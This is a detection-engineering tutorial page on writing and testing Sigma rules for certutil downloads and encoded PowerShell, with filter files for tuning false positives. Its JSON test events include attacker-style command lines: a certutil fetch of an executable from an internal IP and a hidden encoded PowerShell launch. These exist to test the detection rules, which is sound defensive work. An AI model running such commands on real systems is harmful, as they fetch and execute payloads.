---
icon: rule
title: Your first rule
description: Write a certutil rule, prove it with test events and tune it with a filter file.
badges: ["windows / process_creation"]
---

Certutil ships with every copy of Windows and can [download files](https://lolbas-project.github.io/lolbas/Binaries/Certutil/). Attackers use it to fetch a second stage because Microsoft signs it and application control rarely blocks it. This page writes a rule for it, proves the rule with events, and then tunes out the tools that trip it without editing the rule.

> [!TIP] Do this
> 1. Write the rule against a [standard log source](https://sigmahq.io/docs/basics/log-sources.html) with Sigma field names.
> 2. Keep events it must match and events it must ignore next to it, each graded with `_expect`.
> 3. Put exclusions for shared tools in a filter file and convert with `sigma convert -t splunk --filter filters/ rules/`.

## The rule

```sigma live targets="splunk,esql,kusto@microsoft_xdr" focus="7-15"
title: Certutil download
id: 6a1f0d2e-0b9a-4a5e-9d55-2f5c1c3d7e01
status: experimental
logsource:
  product: windows
  category: process_creation
detection:
  img:
    - Image|endswith: '\certutil.exe'
    - OriginalFileName: CertUtil.exe
  cli:
    CommandLine|contains|windash:
      - '-urlcache'
      - '-verifyctl'
  condition: img and cli
falsepositives:
  - Admin scripts that fetch certificate revocation lists
level: high
tags:
  - attack.command-and-control
  - attack.t1105
```
```json events
[
  {"_expect": true, "_note": "An attacker uses certutil to download a.exe from an internal host", "Image": "C:\\Windows\\System32\\certutil.exe", "OriginalFileName": "CertUtil.exe", "CommandLine": "certutil -urlcache -f http://10.0.0.5/a.exe a.exe"},
  {"_expect": true, "_note": "An attacker downloads a file with certutil renamed to cu.exe", "Image": "C:\\Users\\Public\\cu.exe", "OriginalFileName": "CertUtil.exe", "CommandLine": "cu /urlcache /f http://10.0.0.5/a.exe"},
  {"_expect": false, "_note": "A user checks an installer's SHA256 hash with certutil", "Image": "C:\\Windows\\System32\\certutil.exe", "OriginalFileName": "CertUtil.exe", "CommandLine": "certutil -hashfile setup.msi SHA256"}
]
```

The rule matches the download and the renamed copy, and ignores the hash run. Each part below explains one reason why.

<Steps>

### logsource

```yaml
logsource:
  product: windows
  category: process_creation
```

Sysmon writes process starts as event 1, the Security log as event 4688, and Defender as rows in `DeviceProcessEvents`. The rule names none of them. It asks for `process_creation` on `windows`, and the [pipeline](/docs/pipelines) for your SIEM picks the index, table or stream.

> [!WARNING] Use a standard log source
> A custom category such as `windows_process` converts without an error, but no pipeline knows where to find it, so the query searches everything or nothing.

### Selections

```yaml
img:
  - Image|endswith: '\certutil.exe'   # either this
  - OriginalFileName: CertUtil.exe    # or this
```

Attackers [rename the binary](https://attack.mitre.org/techniques/T1036/003/) to dodge name checks. `OriginalFileName` comes from the PE header and survives the rename, so the `cu.exe` event still matches. Keys in one map are AND, items in a list are OR, so `img` reads as "the path ends with certutil.exe, or the original name is CertUtil.exe".

> [!FIELD] Huntress, 2021
> In the Kaseya supply chain attack, the REvil payload copied certutil to `C:\Windows\cert.exe` and used it to decode `agent.crt` into the ransomware dropper ([Huntress](https://www.huntress.com/blog/rapid-response-kaseya-vsa-mass-msp-ransomware-incident), [SigmaHQ rule](https://github.com/SigmaHQ/sigma/blob/master/rules-emerging-threats/2021/TA/Kaseya-Supply-Chain/proc_creation_win_apt_revil_kaseya.yml)). `OriginalFileName` sees through the rename, but this rule would still miss it, because `-decode` is a different switch. SigmaHQ covers it in a [separate rule](https://github.com/SigmaHQ/sigma/blob/master/rules/windows/process_creation/proc_creation_win_certutil_decode.yml).

### Modifiers

Windows programs accept `-` or `/` before a switch, and attackers also use Unicode dashes. The `windash` modifier expands each value into all of those forms.

| Modifier | What it matches | Example |
|---|---|---|
| `contains` | The value anywhere in the field | `CommandLine\|contains: 'urlcache'` |
| `startswith`, `endswith` | The value at the start or end | `Image\|endswith: '\certutil.exe'` |
| `all` | Every value in the list, instead of any one | `CommandLine\|contains\|all: [' -enc', 'bypass']` |
| `windash` | `-`, `/` and the Unicode dashes | `-urlcache` and `/urlcache` |
| `re` | A regular expression, case-sensitive unless you add `\|i` | `CommandLine\|re\|i: '\s-e(nc)?\s'` |
| `cidr` | An IPv4 or IPv6 range | `DestinationIp\|cidr: 10.0.0.0/8` |
| `exists` | The presence of a field, whatever its value | `ParentImage\|exists: false` |
| `fieldref` | The value of another field in the same event | `TargetUser\|fieldref: SubjectUser` |
| `base64offset` | A string inside Base64, at any of its three offsets | `CommandLine\|base64offset\|contains: 'http'` |

Sigma compares values without regard to case unless you add `cased`, but some backends compare case-sensitively. The [SQLite](/docs/sqlite) and [Elastic](/docs/elastic) tracks show where that bites.

### condition

```yaml
condition: img and cli
```

Either selection alone is too common: certutil runs daily without downloading, and other tools accept `-urlcache`. Larger rules use `1 of img*` or `all of cli*` to refer to selections by prefix.

### Metadata

| Field | Why it matters |
|---|---|
| `id` | A UUID that tuning, filters and tickets refer to. Never reuse one. |
| `level` | Routes the alert. Reserve `high` and `critical` for alerts that should wake someone up. |
| `tags` | [ATT&CK](https://attack.mitre.org/techniques/T1105/) IDs, which coverage maps read. |
| `falsepositives` | Known benign causes, so the analyst checks those first. Write `Unknown` or `Unlikely` when you have nothing specific. |

</Steps>

> [!TIP] Remove a modifier and watch the events
> Delete `|windash` from the live rule above. The renamed copy stops matching, because its command line uses `/urlcache`.

Before you write your own rule, read the upstream one. SigmaHQ's [Suspicious Download Via Certutil.EXE](https://github.com/SigmaHQ/sigma/blob/master/rules/windows/process_creation/proc_creation_win_certutil_download.yml) also accepts the `URL` verb and requires `http`, which drops `-verifyctl` runs against local files.

## Prove it with events

A rule that converts can still miss the attack because a field has another name in your SIEM, or fire every hour on a management tool. Test events catch both while you write the rule. The rule below looks for encoded PowerShell, and the second event comes from a configuration manager (`CcmExec.exe`) that runs encoded commands every hour.

```sigma live targets="splunk,esql,kusto@microsoft_xdr"
title: Encoded PowerShell
logsource:
  product: windows
  category: process_creation
detection:
  selection:
    Image|endswith:
      - '\powershell.exe'
      - '\pwsh.exe'
    CommandLine|contains|windash:
      - ' -enc '
      - ' -encodedcommand '
  condition: selection
level: medium
```
```json events
[
  {"_expect": true, "_note": "An attacker launches hidden encoded PowerShell from a cmd prompt", "Image": "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe", "ParentImage": "C:\\Windows\\System32\\cmd.exe", "CommandLine": "powershell -nop -w hidden -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQA"},
  {"_expect": false, "_note": "The SCCM agent runs encoded PowerShell to collect inventory", "Image": "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe", "ParentImage": "C:\\Program Files\\SCCM\\CcmExec.exe", "CommandLine": "powershell -NonInteractive -enc JABzAD0AJwBpAG4AdgBlAG4AdABvAHIAeQAnAA=="},
  {"_expect": false, "_note": "A user starts PowerShell 7 to run a build script", "Image": "C:\\Program Files\\PowerShell\\7\\pwsh.exe", "ParentImage": "C:\\Windows\\explorer.exe", "CommandLine": "pwsh -File build.ps1"}
]
```

The configuration manager matches just like the attack, so it shows as a **False positive**. Before reading on, try to get every event correct. The command line cannot tell the two apart, so look at the other fields in the second event.

> [!FIELD] Microsoft Threat Intelligence, 2023
> Volt Typhoon relied almost entirely on built-in tools, and Microsoft's write-up shows its [LSASS dump command encoded in Base64](https://www.microsoft.com/en-us/security/blog/2023/05/24/volt-typhoon-targets-us-critical-infrastructure-with-living-off-the-land-techniques/). Encoding hides the payload from string matches, which is why the encoding itself is worth a rule, and why that rule needs good exclusions to survive.

> [!WARNING] PowerShell accepts short switches
> `pwsh` [documents `-e` and `-ec`](https://learn.microsoft.com/en-us/powershell/module/microsoft.powershell.core/about/about_pwsh) as aliases of `-EncodedCommand`, and any unambiguous prefix works. The SigmaHQ rule [Suspicious Execution of Powershell with Base64](https://github.com/SigmaHQ/sigma/blob/master/rules/windows/process_creation/proc_creation_win_powershell_encode.yml) lists `-e`, `-en`, `-enc`, `-enco` and `-ec`, then filters out `-Encoding`.

## Exclude it in the rule

An exclusion is an ordinary selection that the condition negates. SigmaHQ names them `filter_*`, and `selection and not 1 of filter_*` covers any filter added later without editing the condition.

```sigma live targets="splunk,esql,kusto@microsoft_xdr"
title: Encoded PowerShell
name: encoded-powershell
logsource:
  product: windows
  category: process_creation
detection:
  selection:
    Image|endswith:
      - '\powershell.exe'
      - '\pwsh.exe'
    CommandLine|contains|windash:
      - ' -enc '
      - ' -encodedcommand '
  filter_sccm:
    ParentImage: 'C:\Program Files\SCCM\CcmExec.exe'
  condition: selection and not 1 of filter_*
level: medium
```
```json events
[
  {"_expect": true, "_note": "An attacker launches hidden encoded PowerShell from a cmd prompt", "Image": "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe", "ParentImage": "C:\\Windows\\System32\\cmd.exe", "CommandLine": "powershell -nop -w hidden -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQA"},
  {"_expect": false, "_note": "The SCCM agent runs encoded PowerShell to collect inventory", "Image": "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe", "ParentImage": "C:\\Program Files\\SCCM\\CcmExec.exe", "CommandLine": "powershell -NonInteractive -enc JABzAD0AJwBpAG4AdgBlAG4AdABvAHIAeQAnAA=="}
]
```

The parent path tells them apart, and all events now behave as expected.

> [!WARNING] Filter on full paths
> `ParentImage|endswith: '\CcmExec.exe'` also passes `C:\Users\Public\CcmExec.exe`. Pin the full path, or add a signer field if your log has one.

## Move it to a filter

A configuration manager trips many rules, and editing a SigmaHQ rule means carrying a patch through every update. A [Sigma filter](https://sigmahq.io/docs/meta/filters.html) moves the exclusion into its own file. It lists the rules it applies to by `id`, and the converter adds its condition at conversion time, so the rules stay byte-for-byte identical to upstream.

The rule below has no `filter_sccm`. The filter covers the configuration manager, but PDQ Deploy also runs encoded PowerShell and shows as a **False positive**. Before reading on, try to fix it in the filter tab.

```sigma live targets="splunk,esql,kusto@microsoft_xdr" focus="2"
title: Encoded PowerShell
id: 9f6a1d2e-5b7c-4c1a-8e3d-2a6b4c8d0e11
logsource:
  product: windows
  category: process_creation
detection:
  selection:
    Image|endswith:
      - '\powershell.exe'
      - '\pwsh.exe'
    CommandLine|contains|windash:
      - ' -enc '
      - ' -encodedcommand '
  condition: selection
level: medium
```
```json events
[
  {"_expect": true, "_note": "An attacker launches hidden encoded PowerShell from a cmd prompt", "Image": "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe", "ParentImage": "C:\\Windows\\System32\\cmd.exe", "CommandLine": "powershell -nop -w hidden -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQA"},
  {"_expect": false, "_note": "The SCCM agent runs encoded PowerShell to collect inventory", "Image": "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe", "ParentImage": "C:\\Program Files\\SCCM\\CcmExec.exe", "CommandLine": "powershell -NonInteractive -enc JABzAD0AJwBpAG4AdgBlAG4AdABvAHIAeQAnAA=="},
  {"_expect": false, "_note": "PDQ Deploy runs encoded PowerShell to list installed hotfixes", "Image": "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe", "ParentImage": "C:\\Windows\\AdminArsenal\\PDQDeployRunner\\service-1\\PDQDeployRunner-1.exe", "CommandLine": "powershell -NoProfile -enc RwBlAHQALQBIAG8AdABGAGkAeAA="}
]
```
```yaml filter focus="6-10"
title: Software deployment tools may encode
logsource:
  product: windows
  category: process_creation
filter:
  rules:
    - 9f6a1d2e-5b7c-4c1a-8e3d-2a6b4c8d0e11 # Encoded PowerShell
    - 2c8e4f61-7a3b-4d9e-b1c5-6f0a8d2e4b77 # PowerShell download cradle
  selection:
    ParentImage: 'C:\Program Files\SCCM\CcmExec.exe'
  condition: not selection
```

Add the PDQ runner as a second `ParentImage` value. Every rule in the `rules:` list picks up the change, and no rule file is touched.

```diff [filters/deployment-tools.yml]
   selection:
-    ParentImage: 'C:\Program Files\SCCM\CcmExec.exe'
+    ParentImage:
+      - 'C:\Program Files\SCCM\CcmExec.exe'
+      - 'C:\Windows\AdminArsenal\PDQDeployRunner\service-1\PDQDeployRunner-1.exe'
```

Keep filters in a folder next to the rules and convert with `sigma convert -t splunk --filter filters/ rules/`. [Filters](/docs/pipelines#filters-for-exclusions) covers how they match rules and when to use a pipeline instead.

## Why rules don't fire

A silent rule looks the same as a quiet network. When a rule passes its test events and finds nothing in production, the rule and the data disagree.

| Symptom | Usual cause |
|---|---|
| Matches in the docs, not in the SIEM | Field names differ. Your SIEM has `process.command_line`, the rule says `CommandLine`. Add a pipeline. |
| Matches some hosts only | Command-line auditing is off on the rest. 4688 without it has no `CommandLine`. |
| Fired last week, silent now | An agent update renamed a field, or events now arrive late. See [late events](/docs/splunk#late-events). |
| Matches nothing on exact values | The backend compares case-sensitively. See [SQLite](/docs/sqlite). |

> [!NOTE] Command lines in 4688 are off by default
> Windows writes the command line into 4688 only when the [Include command line in process creation events](https://learn.microsoft.com/en-us/windows-server/identity/ad-ds/manage/component-updates/command-line-process-auditing) policy is on. Command lines can hold passwords, so anyone who reads the Security log reads them too.

Upload a sample of your events in the [Studio](/) to list the rule fields your data does not have. Keep the test events with the rule, and [Testing in CI](/docs/ci) runs them against your SIEM's pipelines on every pull request.

## References

- [Sigma modifiers](https://sigmahq.io/docs/basics/modifiers.html)
- [Sigma conditions](https://sigmahq.io/docs/basics/conditions.html)
- [Sigma log sources](https://sigmahq.io/docs/basics/log-sources.html)
- [Sigma filters](https://sigmahq.io/docs/meta/filters.html)
- [Sigma specification: Modifiers](https://github.com/SigmaHQ/sigma-specification/blob/main/specification/sigma-appendix-modifiers.md)
- [SigmaHQ: Rule conventions](https://github.com/SigmaHQ/sigma-specification/blob/main/sigmahq/sigmahq-rule-convention.md)
- [SigmaHQ: Contributing and testing](https://github.com/SigmaHQ/sigma/blob/master/CONTRIBUTING.md)
- [LOLBAS: Certutil](https://lolbas-project.github.io/lolbas/Binaries/Certutil/)
- [ATT&CK T1036.003: Rename System Utilities](https://attack.mitre.org/techniques/T1036/003/)
- [ATT&CK T1105: Ingress Tool Transfer](https://attack.mitre.org/techniques/T1105/)
- [SigmaHQ: Suspicious Download Via Certutil.EXE](https://github.com/SigmaHQ/sigma/blob/master/rules/windows/process_creation/proc_creation_win_certutil_download.yml)
- [SigmaHQ: REvil Kaseya Incident Malware Patterns](https://github.com/SigmaHQ/sigma/blob/master/rules-emerging-threats/2021/TA/Kaseya-Supply-Chain/proc_creation_win_apt_revil_kaseya.yml)
- [Huntress: Kaseya VSA mass MSP ransomware incident (2021)](https://www.huntress.com/blog/rapid-response-kaseya-vsa-mass-msp-ransomware-incident)
- [SigmaHQ: Suspicious Execution of Powershell with Base64](https://github.com/SigmaHQ/sigma/blob/master/rules/windows/process_creation/proc_creation_win_powershell_encode.yml)
- [PowerShell: about_Pwsh](https://learn.microsoft.com/en-us/powershell/module/microsoft.powershell.core/about/about_pwsh)
- [Microsoft: Volt Typhoon living-off-the-land techniques (2023)](https://www.microsoft.com/en-us/security/blog/2023/05/24/volt-typhoon-targets-us-critical-infrastructure-with-living-off-the-land-techniques/)
- [Microsoft: Command line process auditing](https://learn.microsoft.com/en-us/windows-server/identity/ad-ds/manage/component-updates/command-line-process-auditing)
- [Atomic Red Team tests](https://github.com/redcanaryco/atomic-red-team)
- [EVTX attack samples](https://github.com/sbousseaden/EVTX-ATTACK-SAMPLES)
- [Nextron: evtx-baseline](https://github.com/NextronSystems/evtx-baseline)
